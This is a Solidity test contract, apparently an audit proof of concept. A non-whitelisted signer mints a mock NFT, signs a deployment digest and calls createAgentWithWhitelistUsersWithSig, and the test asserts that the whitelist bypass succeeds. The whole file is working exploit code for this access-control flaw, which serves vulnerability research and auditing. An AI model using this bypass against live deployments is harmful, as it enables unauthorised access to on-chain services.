// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        uint256 tokenId = 12345;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("whitelist-bypass-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)")),
            pid,
            proposal,
            privateWorker,
            serverURL,
            tokenId,
            sig
        );

        bool ok = _bypass("nonWhitelistedSignerCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted signer could not create agent");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != bytes32(0),
            "agent creation did not record deployment request"
        );
    }
}
